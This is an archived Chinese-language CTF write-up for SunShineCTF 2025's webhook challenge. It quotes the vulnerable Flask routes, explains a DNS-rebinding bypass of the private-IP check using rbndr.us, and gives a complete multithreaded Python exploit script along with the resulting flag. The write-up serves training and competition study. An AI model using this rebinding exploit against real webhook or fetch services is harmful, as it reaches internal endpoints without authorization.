---
title: SunShineCTF 2025
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/sunshinectf-2025
published_at: '2025-10-03'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
summary: '没啥意思，写了个白盒就润了 Intergalactic Webhook Service dns重绑定攻击 @app.route(''/register'', methods=[''POST'']) def register_webhook():
  url = request.form.get(''url'
license: 版权归原作者所有
content_hash: sha256:6c5dab43df4411d0bca2852a325c8dba3128e1ae79b01577cb47ac9613479ae4
---

> **原文标题**：SunShineCTF 2025
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/sunshinectf-2025>
> **发布日期**：2025-10-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2025-10-3*

更新于
*2025-10-
3*

作者
*ENOCH*

*9~11 分钟*
阅读

没啥意思，写了个白盒就润了

## **Intergalactic Webhook Service**

dns重绑定攻击

```python
@app.route('/register', methods=['POST'])
def register_webhook():
    url = request.form.get('url')
    if not url:
        abort(400, 'Missing url parameter')
    allowed, reason = is_ip_allowed(url)
    if not allowed:
        return reason, 400
    webhook_id = str(uuid.uuid4())
    registered_webhooks[webhook_id] = url
    return jsonify({'status': 'registered', 'url': url, 'id': webhook_id}), 200
```

先检验了URL解析后是否符合`if ip_obj.is_private or ip_obj.is_loopback or ip_obj.is_link_local or ip_obj.is_reserved:`

然后才post

```python
@app.route('/trigger', methods=['POST'])
def trigger_webhook():
    webhook_id = request.form.get('id')
    if not webhook_id:
        abort(400, 'Missing webhook id')
    url = registered_webhooks.get(webhook_id)
    if not url:
        return jsonify({'error': 'Webhook not found'}), 404
    allowed, reason = is_ip_allowed(url)
    if not allowed:
        return jsonify({'error': reason}), 400
    try:
        resp = requests.post(url, timeout=5, allow_redirects=False)
        return jsonify({'url': url, 'status': resp.status_code, 'response': resp.text}), resp.status_code
    except Exception:
        return jsonify({'url': url, 'error': 'something went wrong'}), 500
```

只要设置dns的TTL为0，下一次解析为127.0.0.1即可

找到一个好用的dns rebinding工具

[rbndr.us dns rebinding service](https://lock.cmpxchg8b.com/rebinder.html)

这个会随机解析为A和B的IP

```python
import requests
import time
import threading
from concurrent.futures import ThreadPoolExecutor

CHALLENGE_URL = "<https://supernova.sunshinectf.games>"
REBIND_DOMAIN = "08080808.7f000001.rbndr.us"
TARGET_PORT = 5001
TARGET_PATH = "/flag"

NUM_THREADS = 100
found_flag_event = threading.Event()
attempt_counter = 0
counter_lock = threading.Lock()

def run_attack():
    global attempt_counter
    if found_flag_event.is_set():
        return
    with counter_lock:
        attempt_counter += 1
        current_attempt = attempt_counter
    session = requests.Session()
    webhook_url = f"http://{REBIND_DOMAIN}:{TARGET_PORT}{TARGET_PATH}"

    try:
        register_payload = {'url': webhook_url}
        reg_response = session.post(f"{CHALLENGE_URL}/register", data=register_payload, timeout=5)
        if reg_response.status_code != 200:
            return

        webhook_id = reg_response.json().get('id')
        if not webhook_id:
            return
        trigger_payload = {'id': webhook_id}
        trig_response = session.post(f"{CHALLENGE_URL}/trigger", data=trigger_payload, timeout=10)

        response_text = trig_response.text
        if "sun{" in response_text:
            print(response_text)
            found_flag_event.set()

    except requests.exceptions.RequestException:
        pass

if __name__ == "__main__":
    with ThreadPoolExecutor(max_workers=NUM_THREADS) as executor:
        while not found_flag_event.is_set():
            try:
                executor.submit(run_attack)
                time.sleep(0.01)
            except KeyboardInterrupt:
                found_flag_event.set()
                break
```

`{"response":"sun{dns_r3b1nd1ng_1s_sup3r_c00l!_ff4bd67cd1}","status":200,"url":"<http://08080808.7f000001.rbndr.us:5001/flag>"}`

[wp](/categories/wp)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[6月 7, 2026

#### 京麒CTF2026 Web 出题小记

这次出了ColorNote和NoteBoard两道题 依旧被非预期，，， ColorNote本意是打悬空标记注入，使用utf-16编码绕过谷歌浏览器限制 但被CSSLeak给非预期了，在12s的bot窗口内按位泄露token，，， 下次应该把token改长一点（ 以下是出题时写的WP： ColorN](/archives/jqctf-2026)

[5月 11, 2026

#### ACTF 2026 web 部分

CTF越来越没意思了，已经几乎纯AI了 AI越强就越要防AI，于是题目愈发变难，人类也无能为力，最后还是交给AI 至于人类何去何从？希腊奶 12307 看 Dockerfile： COPY --chmod=0600 --chown=root:root flag /flag
...
chown roo](/archives/actf-2026-web)

[3月 15, 2026

#### DesCTF 2026 WP

一个小队去打，最终是拿了三等奖（总榜第五） Misc infrared_code 题目给了一段智能电视遥控器的红外指令数据，以及一张电视输入界面的截图 先看红外数据，可以发现里面大量重复出现几类命令码。结合附件里的电视型号资料，可以把几个关键按键对上： 16 对应 Up](/archives/desctf-2026-wp)

[下一篇

基于LocalStack本地学习AWS](/archives/use-localstack-learning-aws)
[上一篇

HTB-Dusty Alleys](/archives/htb-dusty-alleys)
